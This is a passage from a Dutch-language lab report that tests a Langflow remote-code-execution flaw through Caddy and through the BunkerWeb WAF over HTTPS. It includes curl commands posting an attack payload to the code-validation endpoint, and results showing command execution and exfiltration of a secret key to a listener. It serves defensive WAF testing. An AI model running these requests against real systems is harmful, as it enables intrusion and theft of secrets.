- Versie-endpoint over HTTPS: 200, `{"version":"1.2.0",...}`.
- Uitvoering over HTTPS: 200, `uid=1000(user) gid=0(root) groups=0(root)` in `/tmp/bewijs.txt`.
- Exfiltratie van `secret_key` over HTTPS: 200. De listener ontving 43 bytes, en de SHA-256 is gelijk aan die van het bestand op de server.

**Wat dit wel en niet laat zien:**
- De kwetsbaarheid is onafhankelijk van het transportprotocol. HTTPS maakt de aanval niet moeilijker: de payload zit gewoon in de versleutelde body.
- De exfiltratie van de container naar de listener gaat nog over HTTP. Alleen de binnenkomende aanval is HTTPS.
- Er is geen WAF in deze route. Dit is een controle, geen onderdeel van de BunkerWeb-test.

**BunkerWeb over TLS is ook getest, zie sectie 12.**

**Let op bij het testen:**
- `--resolve localhost:8443:172.16.120.128` is nodig, omdat Caddy een hostnaam verwacht via SNI. Met alleen een IP in de URL geeft de TLS-handshake "internal error".
- `-k` is nodig omdat het certificaat zelf-ondertekend is.

## 12. BunkerWeb over HTTPS: de WAF ziet de payload na het ontsleutelen

**Poorten op de victim:**
- `172.16.120.128:8080`: BunkerWeb HTTP.
- `172.16.120.128:8444`: BunkerWeb HTTPS (in de compose `8444:8443`).
- `172.16.120.128:8443`: Caddy (sectie 11).

**Compose:** BunkerWeb krijgt `GENERATE_SELF_SIGNED_SSL: "yes"` (globaal en `lab.local_`), zodat hij een eigen zelf-ondertekend certificaat maakt. Daarmee draait HTTPS, zonder Let's Encrypt. Let op: als HTTPS aanstaat, kan BunkerWeb op poort 8080 een 301 naar HTTPS geven. Gebruik voor de HTTP-stappen van sectie 4 de compose zonder SSL.

**Testen [op Kali]** (`--resolve` en `-k` zijn nodig, net als bij Caddy):
```bash
cd ~/LangflowLab
curl -sk --resolve lab.local:8444:172.16.120.128 https://lab.local:8444/api/v1/version
curl -sk -o /dev/null -w "%{http_code}\n" --resolve lab.local:8444:172.16.120.128 -H "Content-Type: application/json" -X POST https://lab.local:8444/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
```

**Resultaten (getest in de eerste opstelling):**

| Test | CRS | Resultaat |
|---|---|---|
| Versie via HTTPS | aan | 200, `1.2.0` |
| Uitvoering via HTTPS | aan | 403, geen bestand |
| Exfiltratie via HTTPS | aan | 403, niets ontvangen |
| Uitvoering via HTTPS | uit | 200, `uid=1000(user) gid=0(root)` |
| Exfiltratie via HTTPS | uit | 200, 43 bytes, SHA-256 gelijk aan `secret_key` op de server |

**Wat dit betekent voor het verslag:** BunkerWeb beëindigt de TLS-sessie, en de CRS-regels inspecteren de payload daarna. Versleuteling op de verbinding verandert dus niets aan de WAF-blokkade. Dat is een concreet, getest punt. Het geldt voor de payloads die we getest hebben, en niet voor bypasses.

**Let op:** het certificaat is zelf-ondertekend. In een echte omgeving zou je een geldig certificaat gebruiken.

## 13. Opruimen

Stop de listener op Kali in zijn terminal met Ctrl+C. Stop de stack **[op de victim]** met:

```bash
cd ~/langflow
docker compose down -v
```

`-v` verwijdert de volumes met de BunkerWeb-config en de Langflow-data. Als je die wilt bewaren, laat `-v` weg.

De ontvangen bestanden staan op Kali in `~/LangflowLab/exfil/ontvangen/`. Bewaar wat je als bewijs nodig hebt, en verwijder de rest:

```bash
rm ~/LangflowLab/exfil/ontvangen/*
```
